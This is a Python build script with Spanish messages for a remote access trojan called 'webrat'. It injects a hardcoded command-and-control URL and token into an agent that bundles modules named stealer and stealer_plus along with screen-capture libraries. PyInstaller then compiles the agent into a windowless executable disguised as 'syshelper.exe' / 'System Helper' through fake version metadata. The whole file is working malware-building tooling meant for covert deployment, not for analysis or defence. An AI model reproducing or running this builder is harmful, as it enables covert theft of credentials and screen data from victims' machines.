import os, sys, subprocess
from pathlib import Path

DEFAULT_URL   = "https://webrat-1oqg.onrender.com"
DEFAULT_TOKEN = "aT7f3c9e1b5d8f2a4c6e9b1d3f5a7c8e9b0d2f4a6c8e0b1d"

HERE = Path(__file__).resolve().parent
os.chdir(HERE)

args    = [a for a in sys.argv[1:] if not a.startswith("--")]
flags   = {a for a in sys.argv[1:] if a.startswith("--")}
url     = (args[0] if args else DEFAULT_URL).strip().rstrip("/")
token   = (args[1] if len(args) > 1 else DEFAULT_TOKEN).strip()
console = "--console" in flags

def die(m): print(f"\n[!] {m}\n"); sys.exit(1)

for need in ("agent.py", "mod_ext.py", "stealer_plus.py", "stealer.py"):
    if not (HERE / need).is_file():
        die(f"falta {need} en {HERE} — ¿aplicaste webrat_upgrade.py --apply?")

if not url.startswith(("http://", "https://")):
    die("la URL debe empezar con http:// o https://")
if len(token) < 24:
    die("token demasiado corto")

print(f"\n  URL   : {url}\n  TOKEN : {token[:10]}…{token[-6:]}\n  MODO  : {'console' if console else 'noconsole'}\n")

src = (HERE / "agent.py").read_text(encoding="utf-8")
for old, new in [
    ('os.environ.get("C2_URL", "http://127.0.0.1:8000")', f'os.environ.get("C2_URL", "{url}")'),
    ('os.environ.get("AGENT_TOKEN", "")', f'os.environ.get("AGENT_TOKEN", "{token}")'),
]:
    if old not in src:
        die(f"ancla no encontrada: {old}")
    src = src.replace(old, new, 1)

if url not in src or token not in src:
    die("la inyección no se aplicó")

(HERE / "_build_agent.py").write_text(src, encoding="utf-8")
print("  [ok] _build_agent.py generado")

vfile = HERE / "_version.txt"
vfile.write_text(
    "VSVersionInfo(\n  ffi=FixedFileInfo(filevers=(1,0,0,0), prodvers=(1,0,0,0), "
    "mask=0x3f, flags=0x0, OS=0x40004, fileType=0x1, subtype=0x0, date=(0,0)),\n"
    "  kids=[StringFileInfo([StringTable('040904B0', [\n"
    "    StringStruct('FileDescription','SysHelper'),\n"
    "    StringStruct('FileVersion','1.0.0.0'),\n"
    "    StringStruct('InternalName','syshelper'),\n"
    "    StringStruct('OriginalFilename','syshelper.exe'),\n"
    "    StringStruct('ProductName','System Helper'),\n"
    "    StringStruct('ProductVersion','1.0.0.0')])]),\n"
    "  VarFileInfo([VarStruct('Translation',[1033,1200])])]\n)\n",
    encoding="utf-8")

cmd = [sys.executable, "-m", "PyInstaller", "--onefile", "--clean", "--noconfirm",
       "--collect-all", "mss", "--collect-all", "PIL", "--collect-submodules", "Crypto",
       "--hidden-import", "mod_ext", "--hidden-import", "stealer_plus",
       "--hidden-import", "stealer", "--hidden-import", "websocket",
       "--name", "syshelper", "--distpath", "dist", "--workpath", "build", "--specpath", "."]
cmd.append("--console" if console else "--noconsole")
cmd += ["--version-file", str(vfile), "_build_agent.py"]

print("  [..] compilando (1-3 min)\n")
r = subprocess.run(cmd)

exe = HERE / "dist" / ("syshelper.exe" if os.name == "nt" else "syshelper")
if r.returncode != 0 or not exe.is_file():
    die("PyInstaller falló — mirá la salida de arriba")

print(f"\n  [ok] {exe}  ({exe.stat().st_size/1048576:.1f} MB)\n")